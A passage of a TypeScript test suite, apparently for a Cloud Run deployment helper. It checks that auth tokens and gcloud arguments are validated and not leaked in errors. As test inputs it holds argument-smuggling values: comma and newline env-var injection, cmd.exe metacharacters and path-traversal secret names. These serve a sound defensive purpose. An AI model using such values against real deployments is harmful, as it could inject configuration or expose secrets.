        expect(secretIndex).toBeGreaterThan(-1);
        expect(gcloudArgs[secretIndex + 1]).toBe(
          `${AUTH_TOKEN_ENV_VAR}=${authTokenSecret}`,
        );
        expect(gcloudArgs).not.toContain('--update-env-vars');
      },
    );

    it.each([
      '--set-secrets=OTHER=sec:1',
      '--update-secrets=OTHER=sec:1',
      '--remove-secrets=OTHER',
      '--clear-secrets',
    ])(
      'rejects conflicting %s when authTokenSecret is managed by ADK',
      async (extraArg) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            allowUnauthenticated: undefined,
            authTokenSecret: 'my-secret:latest',
            extraGcloudArgs: [extraArg],
          }),
        ).rejects.toThrow(/conflict with ADK's automatic configuration/);

        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('rejects specifying both authToken and authTokenSecret', async () => {
      await expect(
        deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: undefined,
          authToken: 'inline-token',
          authTokenSecret: 'my-secret:latest',
        }),
      ).rejects.toThrow(
        /Cannot specify both --auth_token and --auth_token_secret/,
      );

      expect(execMock).not.toHaveBeenCalled();
      expect(spawnMock).not.toHaveBeenCalled();
    });

    it.each([
      {label: 'empty string', value: ''},
      {label: 'whitespace-only', value: '   \t '},
      {label: 'comma delimiter', value: 'part1,OTHER_VAR=injected'},
      {label: 'internal space', value: 'secret-tok with spaces'},
      {label: 'newline', value: 'secret-tok\nEXTRA=1'},
      {label: 'carriage return', value: 'secret-tok\rEXTRA=1'},
      {label: 'null control byte', value: 'secret-tok\x00tail'},
      {label: 'DEL control byte', value: 'secret-tok\x7ftail'},
      {label: 'non-ASCII character', value: 'secret-tok-café'},
    ])(
      'rejects invalid authToken ($label) without echoing the raw token',
      async ({value}) => {
        let errorMessage = '';
        try {
          await deployToCloudRun({
            ...defaultOptions,
            allowUnauthenticated: undefined,
            authToken: value,
          });
        } catch (error: unknown) {
          if (error instanceof Error) {
            errorMessage = error.message;
          }
        }

        expect(errorMessage).toContain('Invalid --auth_token');
        if (value.trim().length > 0) {
          expect(errorMessage).not.toContain(value);
          expect(errorMessage).not.toContain('secret-tok');
          expect(errorMessage).not.toContain('injected');
        }
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {label: 'empty string', value: ''},
      {label: 'comma delimiter', value: 'a2a-secret,OTHER=1'},
      {label: 'internal space', value: 'a2a-secret with spaces'},
      {label: 'newline', value: 'a2a-secret\nOTHER=1'},
      {label: 'null control byte', value: 'a2a-secret\x00tail'},
      {label: 'non-ASCII character', value: 'a2a-secret-café'},
    ])(
      'rejects invalid a2aAuthToken ($label) without echoing the raw token',
      async ({value}) => {
        let errorMessage = '';
        try {
          await deployToCloudRun({
            ...defaultOptions,
            a2a: true,
            a2aAuthToken: value,
          });
        } catch (error: unknown) {
          if (error instanceof Error) {
            errorMessage = error.message;
          }
        }

        expect(errorMessage).toContain('Invalid --a2a_auth_token');
        if (value.trim().length > 0) {
          expect(errorMessage).not.toContain('a2a-secret');
        }
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      '',
      '   ',
      'missing-version',
      'bad secret:1',
      'sec:1,OTHER=2',
      'projects/../secrets/foo:1',
      'projects/./secrets/foo:1',
    ])('rejects invalid authTokenSecret %j', async (authTokenSecret) => {
      await expect(
        deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: undefined,
          authTokenSecret,
        }),
      ).rejects.toThrow(/Invalid --auth_token_secret/);

      expect(spawnMock).not.toHaveBeenCalled();
    });

    it.each<{
      label: string;
      extraGcloudArgs: string[];
      platform?: typeof process.platform;
    }>([
      {
        label: '--set-env-vars= form',
        extraGcloudArgs: ['--set-env-vars=FOO=1,ADK_AUTH_TOKEN=ext-token'],
      },
      {
        label: '--set-env-vars space-separated form',
        extraGcloudArgs: ['--set-env-vars', 'ADK_AUTH_TOKEN=ext-token'],
      },
      {
        label:
          '--update-env-vars with custom gcloud delimiter and comma in token',
        extraGcloudArgs: [
          '--update-env-vars=^:^FOO=a,b:ADK_AUTH_TOKEN=ext,token',
        ],
        platform: 'linux',
      },
      {
        label:
          '--update-env-vars overwriting an earlier invalid token with a valid token',
        extraGcloudArgs: [
          '--update-env-vars=ADK_AUTH_TOKEN=bad\u00e9,ADK_AUTH_TOKEN=ext-token',
        ],
      },
      {
        label: '--set-secrets= form',
        extraGcloudArgs: ['--set-secrets=ADK_AUTH_TOKEN=my-secret:latest'],
      },
      {
        label: '--update-secrets space-separated form',
        extraGcloudArgs: ['--update-secrets', 'ADK_AUTH_TOKEN=my-secret:1'],
      },
      {
        label: '--update-env-vars where later assignment is non-empty',
        extraGcloudArgs: [
          '--update-env-vars=ADK_AUTH_TOKEN=,ADK_AUTH_TOKEN=ext-token',
        ],
      },
      {
        label: '--set-env-vars ADK_AUTH_TOKEN alongside unrelated secrets flag',
        extraGcloudArgs: [
          '--set-env-vars=ADK_AUTH_TOKEN=ext-token',
          '--set-secrets=OTHER=sec:1',
        ],
      },
      {
        label: 'repeated --set-env-vars flags merging keys',
        extraGcloudArgs: [
          '--set-env-vars=ADK_AUTH_TOKEN=ext-token',
          '--set-env-vars=FOO=bar',
        ],
      },
      {
        label: 'repeated --set-secrets flags merging keys',
        extraGcloudArgs: [
          '--set-secrets=ADK_AUTH_TOKEN=sec:1',
          '--set-secrets=OTHER=sec:2',
        ],
      },
      {
        label:
          '--update-env-vars with --remove-env-vars (gcloud removes before updating)',
        extraGcloudArgs: [
          '--update-env-vars=ADK_AUTH_TOKEN=ext-token',
          '--remove-env-vars=ADK_AUTH_TOKEN',
        ],
      },
      {
        label:
          '--update-secrets with --remove-secrets (gcloud removes before updating)',
        extraGcloudArgs: [
          '--update-secrets=ADK_AUTH_TOKEN=sec:1',
          '--remove-secrets=ADK_AUTH_TOKEN',
        ],
      },
    ])(
      'accepts external ADK_AUTH_TOKEN supplied via $label',
      async ({extraGcloudArgs, platform}) => {
        const originalPlatform = process.platform;
        if (platform !== undefined) {
          Object.defineProperty(process, 'platform', {
            value: platform,
            configurable: true,
          });
        }
        try {
          await deployToCloudRun({
            ...defaultOptions,
            allowUnauthenticated: undefined,
            extraGcloudArgs,
          });

          expect(spawnMock).toHaveBeenCalledTimes(1);
          const gcloudArgs = spawnMock.mock.calls[0][1];
          for (const arg of extraGcloudArgs) {
            expect(gcloudArgs).toContain(arg);
          }
        } finally {
          if (platform !== undefined) {
            Object.defineProperty(process, 'platform', {
              value: originalPlatform,
              configurable: true,
            });
          }
        }
      },
    );

    it.each([
      {
        label: '--set-env-vars=ADK_AUTH_TOKEN=',
        args: ['--set-env-vars=ADK_AUTH_TOKEN='],
      },
      {
        label: '--set-secrets=OTHER_VAR=my-secret:latest',
        args: ['--set-secrets=OTHER_VAR=my-secret:latest'],
      },
      {
        label: 'repeated key cleared later in --update-env-vars',
        args: ['--update-env-vars=ADK_AUTH_TOKEN=tok,ADK_AUTH_TOKEN='],
      },
      {
        label: 'repeated key cleared later in --update-secrets',
        args: ['--update-secrets=ADK_AUTH_TOKEN=sec:1,ADK_AUTH_TOKEN='],
      },
      {
        label: '--set-env-vars cleared by subsequent --clear-env-vars',
        args: ['--set-env-vars=ADK_AUTH_TOKEN=tok\u00e9', '--clear-env-vars'],
      },
      {
        label: '--set-secrets cleared by subsequent --clear-secrets',
        args: ['--set-secrets=ADK_AUTH_TOKEN=sec:1', '--clear-secrets'],
      },
      {
        label: '--set-secrets removed by subsequent --remove-secrets',
        args: [
          '--set-secrets=ADK_AUTH_TOKEN=sec:1',
          '--remove-secrets',
          'ADK_AUTH_TOKEN',
        ],
      },
    ])(
      'still fails fast when external gcloud args ($label) do not set a non-empty ADK_AUTH_TOKEN',
      async ({args: extraGcloudArgs}) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            allowUnauthenticated: undefined,
            extraGcloudArgs,
          }),
        ).rejects.toThrow(
          /Refusing to deploy to Cloud Run without API authentication/,
        );

        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'whitespace-only ADK_AUTH_TOKEN via --update-env-vars',
        args: ['--update-env-vars', 'ADK_AUTH_TOKEN=   '],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /token must not be empty or whitespace-only/,
      },
      {
        label: 'non-ASCII ADK_AUTH_TOKEN via --update-env-vars',
        args: ['--update-env-vars=ADK_AUTH_TOKEN=ext-secret-tok\u00e9'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /printable non-whitespace ASCII/,
      },
      {
        label: 'internal-whitespace ADK_AUTH_TOKEN via --set-env-vars',
        args: ['--set-env-vars=ADK_AUTH_TOKEN=ext-secret with spaces'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /printable non-whitespace ASCII/,
      },
      {
        label: 'newline in ADK_AUTH_TOKEN via --update-env-vars',
        args: ['--update-env-vars=ADK_AUTH_TOKEN=ext-secret\nnext'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /newlines or control characters/,
      },
      {
        label: 'non-ASCII ADK_A2A_AUTH_TOKEN via --update-env-vars',
        args: ['--update-env-vars=ADK_A2A_AUTH_TOKEN=ext-secret-tok\u00e9'],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /printable non-whitespace ASCII/,
      },
      {
        label:
          'invalid ADK_A2A_AUTH_TOKEN retained across repeated --set-env-vars',
        args: [
          '--set-env-vars=ADK_A2A_AUTH_TOKEN=ext-secret with space',
          '--set-env-vars=ADK_AUTH_TOKEN=valid-token',
        ],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /printable non-whitespace ASCII/,
      },
      {
        label:
          'invalid ADK_AUTH_TOKEN in --update-env-vars not masked by --remove-env-vars',
        args: [
          '--update-env-vars=ADK_AUTH_TOKEN=ext-secret\u00e9',
          '--remove-env-vars=FOO,ADK_AUTH_TOKEN',
        ],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /printable non-whitespace ASCII/,
      },
    ])(
      'rejects invalid external env-var token ($label) before staging without echoing the raw token',
      async ({args: extraGcloudArgs, expectedVar, expectedReason}) => {
        let errorMessage = '';
        try {
          await deployToCloudRun({
            ...defaultOptions,
            project: '',
            region: '',
            tempFolder: undefined,
            allowUnauthenticated: true,
            extraGcloudArgs,
          });
        } catch (error: unknown) {
          if (error instanceof Error) {
            errorMessage = error.message;
          }
        }

        expect(errorMessage).toContain(`Invalid ${expectedVar}`);
        expect(errorMessage).toMatch(expectedReason);
        expect(errorMessage).not.toContain('ext-secret');
        expect(execMock).not.toHaveBeenCalled();
        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'whitespace-only ADK_AUTH_TOKEN via --update-env-vars',
        args: ['--update-env-vars', 'ADK_AUTH_TOKEN=   '],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /token must not be empty or whitespace-only/,
      },
      {
        label: 'internal-whitespace ADK_AUTH_TOKEN via --set-env-vars',
        args: ['--set-env-vars=ADK_AUTH_TOKEN=ext-secret with spaces'],
        expectedVar: AUTH_TOKEN_ENV_VAR,
        expectedReason: /printable non-whitespace ASCII/,
      },
      {
        label:
          'invalid ADK_A2A_AUTH_TOKEN retained across repeated --set-env-vars',
        args: [
          '--set-env-vars=ADK_A2A_AUTH_TOKEN=ext-secret with space',
          '--set-env-vars=ADK_AUTH_TOKEN=valid-token',
        ],
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
        expectedReason: /printable non-whitespace ASCII/,
      },
    ])(
      'preserves RFC 6750 validation errors for $label on win32 without echoing the raw token',
      async ({args: extraGcloudArgs, expectedVar, expectedReason}) => {
        const originalPlatform = process.platform;
        Object.defineProperty(process, 'platform', {
          value: 'win32',
          configurable: true,
        });
        try {
          let errorMessage = '';
          try {
            await deployToCloudRun({
              ...defaultOptions,
              project: '',
              region: '',
              tempFolder: undefined,
              allowUnauthenticated: true,
              extraGcloudArgs,
            });
          } catch (error: unknown) {
            if (error instanceof Error) {
              errorMessage = error.message;
            }
          }

          expect(errorMessage).toContain(`Invalid ${expectedVar}`);
          expect(errorMessage).toMatch(expectedReason);
          expect(errorMessage).not.toContain('ext-secret');
          expect(execMock).not.toHaveBeenCalled();
          expect(createTempDir).not.toHaveBeenCalled();
          expect(spawnMock).not.toHaveBeenCalled();
        } finally {
          Object.defineProperty(process, 'platform', {
            value: originalPlatform,
            configurable: true,
          });
        }
      },
    );

    it.each(['--allow-unauthenticated', '--no-allow-unauthenticated'])(
      'passes %s through to gcloud run deploy untouched',
      async (iamFlag) => {
        await deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: undefined,
          authToken: 'api-token',
          extraGcloudArgs: [iamFlag],
        });

        const gcloudArgs = spawnMock.mock.calls[0][1];
        expect(gcloudArgs).toContain(iamFlag);
      },
    );

    it('merges --labels=k=v and --labels k=v with created-by=adk without trailing commas or duplicate flags', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        extraGcloudArgs: [
          '--labels=env=prod',
          '--labels',
          'team=core',
          '--labels=',
          '--labels',
          '',
          '--allow-unauthenticated',
        ],
      });

      const gcloudArgs = spawnMock.mock.calls[0][1];
      const labelsIndices = gcloudArgs.reduce<number[]>(
        (acc, arg, idx) => (arg === '--labels' ? [...acc, idx] : acc),
        [],
      );
      expect(labelsIndices).toHaveLength(1);
      expect(gcloudArgs[labelsIndices[0] + 1]).toBe(
        'created-by=adk,env=prod,team=core',
      );
      expect(gcloudArgs).toContain('--allow-unauthenticated');
      expect(gcloudArgs.some((arg) => arg.startsWith('--labels='))).toBe(false);
    });

    it('warns when deploying with the Web UI enabled', async () => {
      const consoleWarnSpy = vi.spyOn(console, 'warn');

      await deployToCloudRun({...defaultOptions, withUi: true});

      expect(consoleWarnSpy).toHaveBeenCalledWith(WITH_UI_WARNING_MESSAGE);
    });

    it.each([
      {label: 'authToken', overrides: {authToken: 'api-token'}},
      {label: 'authTokenSecret', overrides: {authTokenSecret: 'my-secret:1'}},
      {
        label: 'external ADK_AUTH_TOKEN',
        overrides: {extraGcloudArgs: ['--set-secrets=ADK_AUTH_TOKEN=sec:1']},
      },
    ])(
      'suppresses the unauthenticated A2A warning when $label is configured',
      async ({overrides}) => {
        const consoleWarnSpy = vi.spyOn(console, 'warn');

        await deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: undefined,
          a2a: true,
          ...overrides,
        });

        expect(consoleWarnSpy).not.toHaveBeenCalledWith(
          expect.stringContaining('WITHOUT authentication'),
        );
      },
    );

    it.each(['%', '^', '&', '|', '<', '>', '"'])(
      'rejects Windows cmd.exe metacharacter %j in authToken and a2aAuthToken on win32 without echoing the raw token',
      async (metachar) => {
        const originalPlatform = process.platform;
        Object.defineProperty(process, 'platform', {
          value: 'win32',
          configurable: true,
        });
        try {
          const unsafeToken = `win-secret${metachar}tail`;
          for (const [flagName, overrides] of [
            [
              '--auth_token',
              {allowUnauthenticated: undefined, authToken: unsafeToken},
            ],
            ['--a2a_auth_token', {a2a: true, a2aAuthToken: unsafeToken}],
          ] as const) {
            let errorMessage = '';
            try {
              await deployToCloudRun({
                ...defaultOptions,
                ...overrides,
              });
            } catch (error: unknown) {
              if (error instanceof Error) {
                errorMessage = error.message;
              }
            }

            expect(errorMessage).toContain(`Invalid ${flagName}`);
            expect(errorMessage).toContain('Windows cmd.exe metacharacters');
            expect(errorMessage).not.toContain('win-secret');
          }
          expect(spawnMock).not.toHaveBeenCalled();
        } finally {
          Object.defineProperty(process, 'platform', {
            value: originalPlatform,
            configurable: true,
          });
        }
      },
    );

    it('allows non-comma cmd.exe metacharacters in authToken on non-Windows platforms', async () => {
      const originalPlatform = process.platform;
      Object.defineProperty(process, 'platform', {
        value: 'linux',
        configurable: true,
      });
      try {
        await deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: undefined,
          authToken: 'safe%tok&val',
        });

        const gcloudArgs = spawnMock.mock.calls[0][1];
        const envIndex = gcloudArgs.indexOf('--update-env-vars');
        expect(gcloudArgs[envIndex + 1]).toBe(
          `${AUTH_TOKEN_ENV_VAR}=safe%tok&val`,
        );
      } finally {
        Object.defineProperty(process, 'platform', {
          value: originalPlatform,
          configurable: true,
        });
      }
    });

    it('names recognized gcloud auth flags and mentions --env-vars-file in the fail-fast refusal message', async () => {
      let errorMessage = '';
      try {
        await deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: undefined,
          extraGcloudArgs: ['--env-vars-file=env.yaml'],
        });
      } catch (error: unknown) {
        if (error instanceof Error) {
          errorMessage = error.message;
        }
      }

      expect(errorMessage).toContain(
        '--set-env-vars/--update-env-vars/--set-secrets/--update-secrets',
      );
      expect(errorMessage).toContain('--env-vars-file');
      expect(errorMessage).toContain('--allow_unauthenticated_api');
      expect(spawnMock).not.toHaveBeenCalled();
    });

    it('trims leading and trailing whitespace from authToken and a2aAuthToken on win32 so cmd.exe cannot split gcloud args', async () => {
      const originalPlatform = process.platform;
      Object.defineProperty(process, 'platform', {
        value: 'win32',
        configurable: true,
      });
      try {
        await deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: undefined,
          a2a: true,
          authToken: '  padded-api-token  ',
          a2aAuthToken: '  padded-a2a-token  ',
        });

        const gcloudArgs = spawnMock.mock.calls[0][1];
        const envIndex = gcloudArgs.indexOf('--update-env-vars');
        expect(envIndex).toBeGreaterThan(-1);
        expect(gcloudArgs[envIndex + 1]).toBe(
          `${AUTH_TOKEN_ENV_VAR}=padded-api-token,${A2A_AUTH_TOKEN_ENV_VAR}=padded-a2a-token`,
        );
        expect(gcloudArgs[envIndex + 1]).not.toMatch(/\s/);
      } finally {
        Object.defineProperty(process, 'platform', {
          value: originalPlatform,
          configurable: true,
        });
      }
    });

    it('forwards allowUnauthenticated and enableDevRoutes into the generated Dockerfile', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        allowUnauthenticated: true,
        enableDevRoutes: true,
      });

      const dockerfileCall = (saveToFile as Mock).mock.calls.find(
        (call) =>
          call[0] === path.join(resolvedDefaultTempFolder, 'Dockerfile'),
      );
      const dockerfileContent = String(dockerfileCall?.[1] ?? '');
      expect(dockerfileContent).toContain('--allow_unauthenticated_api');
      expect(dockerfileContent).toContain('--enable_dev_routes');
    });

    it.each([
      {label: 'authToken', overrides: {authToken: 'api-token'}},
      {label: 'authTokenSecret', overrides: {authTokenSecret: 'my-secret:1'}},
      {
        label: 'external --set-env-vars ADK_AUTH_TOKEN',
        overrides: {extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=tok']},
      },
      {
        label: 'external --set-secrets ADK_AUTH_TOKEN',
        overrides: {extraGcloudArgs: ['--set-secrets=ADK_AUTH_TOKEN=sec:1']},
      },
    ])(
      'rejects combining --allow_unauthenticated_api with $label and points to --allow-unauthenticated',
      async ({overrides}) => {
        let errorMessage = '';
        try {
          await deployToCloudRun({
            ...defaultOptions,
            tempFolder: undefined,
            allowUnauthenticated: true,
            ...overrides,
          });
        } catch (error: unknown) {
          if (error instanceof Error) {
            errorMessage = error.message;
          }
        }

        expect(errorMessage).toContain(
          'Cannot combine --allow_unauthenticated_api',
        );
        expect(errorMessage).toContain('--allow-unauthenticated');
        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([['--flags-file=flags.yaml'], ['--flags-file', 'flags.yaml']])(
      'rejects --flags-file in extraGcloudArgs (%j) as an ADK-managed argument',
      async (...extraGcloudArgs) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            extraGcloudArgs,
          }),
        ).rejects.toThrow(
          /--flags-file.*conflict with ADK's automatic configuration/,
        );

        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'authToken with external ADK_AUTH_TOKEN secret',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'api-token',
          extraGcloudArgs: ['--set-secrets=ADK_AUTH_TOKEN=sec:1'],
        },
        expectedVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'authTokenSecret with external ADK_AUTH_TOKEN env var',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=api-token'],
        },
        expectedVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'external ADK_AUTH_TOKEN in both env and secrets',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=api-token',
            '--set-secrets=ADK_AUTH_TOKEN=sec:1',
          ],
        },
        expectedVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'a2aAuthToken with external ADK_A2A_AUTH_TOKEN secret',
        overrides: {
          a2a: true,
          a2aAuthToken: 'a2a-token',
          extraGcloudArgs: ['--set-secrets=ADK_A2A_AUTH_TOKEN=sec:1'],
        },
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'external ADK_A2A_AUTH_TOKEN in both env and secrets',
        overrides: {
          a2a: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_A2A_AUTH_TOKEN=a2a-token',
            '--set-secrets=ADK_A2A_AUTH_TOKEN=sec:1',
          ],
        },
        expectedVar: A2A_AUTH_TOKEN_ENV_VAR,
      },
    ])(
      'rejects cross-channel env/secret conflict ($label) before staging',
      async ({overrides, expectedVar}) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            tempFolder: undefined,
            ...overrides,
          }),
        ).rejects.toThrow(
          new RegExp(
            `Cannot configure ${expectedVar} as both an environment variable and a Cloud Run secret binding`,
          ),
        );

        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'authToken',
        overrides: {allowUnauthenticated: undefined, authToken: 'inline-tok'},
      },
      {
        label: 'a2aAuthToken',
        overrides: {a2a: true, a2aAuthToken: 'inline-a2a-tok'},
      },
      {
        label: 'external --set-env-vars ADK_AUTH_TOKEN',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok'],
        },
      },
    ])(
      'caps --verbosity at info and disables gcloud file logging when inline tokens ($label) are passed',
      async ({overrides}) => {
        await deployToCloudRun({
          ...defaultOptions,
          logLevel: 'debug',
          ...overrides,
        });

        const [, gcloudArgs, spawnOpts] = spawnMock.mock.calls[0];
        const verbosityIdx = gcloudArgs.indexOf('--verbosity');
        expect(gcloudArgs[verbosityIdx + 1]).toBe('info');
        expect(spawnOpts).toMatchObject({
          stdio: 'inherit',
          env: expect.objectContaining({
            CLOUDSDK_CORE_DISABLE_FILE_LOGGING: '1',
          }),
        });
      },
    );

    it('preserves --verbosity debug and default gcloud logging when using Secret Manager without inline tokens', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        allowUnauthenticated: undefined,
        logLevel: 'debug',
        authTokenSecret: 'my-secret:latest',
      });

      const [, gcloudArgs, spawnOpts] = spawnMock.mock.calls[0];
      const verbosityIdx = gcloudArgs.indexOf('--verbosity');
      expect(gcloudArgs[verbosityIdx + 1]).toBe('debug');
      expect(spawnOpts).not.toHaveProperty('env');
    });

    it('splits custom-delimited --labels values before merging with created-by=adk', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        extraGcloudArgs: ['--labels=^:^env=prod:team=core'],
      });

      const gcloudArgs = spawnMock.mock.calls[0][1];
      const labelsIndex = gcloudArgs.indexOf('--labels');
      expect(labelsIndex).toBeGreaterThan(-1);
      expect(gcloudArgs[labelsIndex + 1]).toBe(
        'created-by=adk,env=prod,team=core',
      );
    });

    it.each([
      {
        label: '--set-env-vars ADK_A2A_AUTH_TOKEN',
        extraGcloudArgs: ['--set-env-vars=ADK_A2A_AUTH_TOKEN=ext-a2a-token'],
      },
      {
        label: '--set-secrets ADK_A2A_AUTH_TOKEN',
        extraGcloudArgs: ['--set-secrets=ADK_A2A_AUTH_TOKEN=a2a-sec:1'],
      },
    ])(
      'suppresses the unauthenticated A2A warning when $label is set alongside --allow_unauthenticated_api',
      async ({extraGcloudArgs}) => {
        const consoleWarnSpy = vi.spyOn(console, 'warn');

        await deployToCloudRun({
          ...defaultOptions,
          allowUnauthenticated: true,
          a2a: true,
          extraGcloudArgs,
        });

        expect(consoleWarnSpy).not.toHaveBeenCalledWith(
          expect.stringContaining('WITHOUT authentication'),
        );
      },
    );

    it.each([
      {
        label: 'cmd.exe metacharacter in external ADK_AUTH_TOKEN',
        extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=win-ext%tok'],
        expectedReason: /Windows cmd\.exe metacharacters/,
      },
      {
        label: 'surrounding whitespace in external ADK_AUTH_TOKEN',
        extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN= win-ext-tok '],
        expectedReason: /leading or trailing whitespace/,
      },
    ])(
      'rejects $label on win32 without echoing the raw token',
      async ({extraGcloudArgs, expectedReason}) => {
        const originalPlatform = process.platform;
        Object.defineProperty(process, 'platform', {
          value: 'win32',
          configurable: true,
        });
        try {
          let errorMessage = '';
          try {
            await deployToCloudRun({
              ...defaultOptions,
              allowUnauthenticated: undefined,
              extraGcloudArgs,
            });
          } catch (error: unknown) {
            if (error instanceof Error) {
              errorMessage = error.message;
            }
          }

          expect(errorMessage).toContain(`Invalid ${AUTH_TOKEN_ENV_VAR}`);
          expect(errorMessage).toMatch(expectedReason);
          expect(errorMessage).not.toContain('win-ext');
          expect(spawnMock).not.toHaveBeenCalled();
        } finally {
          Object.defineProperty(process, 'platform', {
            value: originalPlatform,
            configurable: true,
          });
        }
      },
    );

    it.each([
      {
        label: 'authToken',
        overrides: {allowUnauthenticated: undefined, authToken: 'inline-tok'},
      },
      {
        label: 'a2aAuthToken',
        overrides: {a2a: true, a2aAuthToken: 'inline-a2a-tok'},
      },
      {
        label: 'external --set-env-vars ADK_AUTH_TOKEN',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok'],
        },
      },
      {
        label: 'ADK_AUTH_TOKEN followed by --clear-env-vars',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-secret',
            '--clear-env-vars',
          ],
        },
      },
      {
        label: 'ADK_AUTH_TOKEN followed by --remove-env-vars',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-secret',
            '--remove-env-vars=ADK_AUTH_TOKEN',
          ],
        },
      },
      {
        label: 'ADK_AUTH_TOKEN overwritten by empty assignment',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--update-env-vars=ADK_AUTH_TOKEN=inline-secret,ADK_AUTH_TOKEN=',
          ],
        },
      },
      {
        label: 'ADK_A2A_AUTH_TOKEN followed by --clear-env-vars',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--set-env-vars=ADK_A2A_AUTH_TOKEN=inline-a2a-secret',
            '--clear-env-vars',
          ],
        },
      },
    ])(
      'sets CLOUDSDK_CORE_LOG_HTTP=0 and caps --verbosity at info even when CLOUDSDK_CORE_LOG_HTTP is pre-set for $label',
      async ({overrides}) => {
        vi.stubEnv('CLOUDSDK_CORE_LOG_HTTP', 'true');

        await deployToCloudRun({
          ...defaultOptions,
          logLevel: 'debug',
          ...overrides,
        });

        const [, gcloudArgs, spawnOpts] = spawnMock.mock.calls[0];
        const verbosityIdx = gcloudArgs.indexOf('--verbosity');
        expect(gcloudArgs[verbosityIdx + 1]).toBe('info');
        expect(spawnOpts).toMatchObject({
          stdio: 'inherit',
          env: expect.objectContaining({
            CLOUDSDK_CORE_DISABLE_FILE_LOGGING: '1',
            CLOUDSDK_CORE_LOG_HTTP: '0',
          }),
        });
      },
    );

    it.each([
      {
        label: 'authToken with mixed-case process.env logging keys',
        overrides: {allowUnauthenticated: undefined, authToken: 'inline-tok'},
      },
      {
        label:
          'external inline ADK_AUTH_TOKEN with mixed-case process.env logging keys',
        overrides: {
          allowUnauthenticated: undefined,
          extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok'],
        },
      },
    ])(
      'strips case-insensitive CLOUDSDK_CORE_LOG_HTTP and CLOUDSDK_CORE_DISABLE_FILE_LOGGING collisions for $label',
      async ({overrides}) => {
        vi.stubEnv('cloudsdk_core_log_http', 'true');
        vi.stubEnv('Cloudsdk_Core_Disable_File_Logging', '0');

        await deployToCloudRun({
          ...defaultOptions,
          ...overrides,
        });

        const [, , spawnOpts] = spawnMock.mock.calls[0];
        const env = (spawnOpts as {env: Record<string, string | undefined>})
          .env;
        expect(env['CLOUDSDK_CORE_LOG_HTTP']).toBe('0');
        expect(env['CLOUDSDK_CORE_DISABLE_FILE_LOGGING']).toBe('1');
        expect(
          Object.keys(env).filter(
            (key) => key.toUpperCase() === 'CLOUDSDK_CORE_LOG_HTTP',
          ),
        ).toEqual(['CLOUDSDK_CORE_LOG_HTTP']);
        expect(
          Object.keys(env).filter(
            (key) => key.toUpperCase() === 'CLOUDSDK_CORE_DISABLE_FILE_LOGGING',
          ),
        ).toEqual(['CLOUDSDK_CORE_DISABLE_FILE_LOGGING']);
      },
    );

    it.each([
      {
        label: 'authToken with --log-http',
        overrides: {
          allowUnauthenticated: undefined,
          authToken: 'inline-tok',
          extraGcloudArgs: ['--log-http'],
        },
      },
      {
        label: 'a2aAuthToken with --log-http=true',
        overrides: {
          a2a: true,
          a2aAuthToken: 'inline-a2a-tok',
          extraGcloudArgs: ['--log-http=true'],
        },
      },
      {
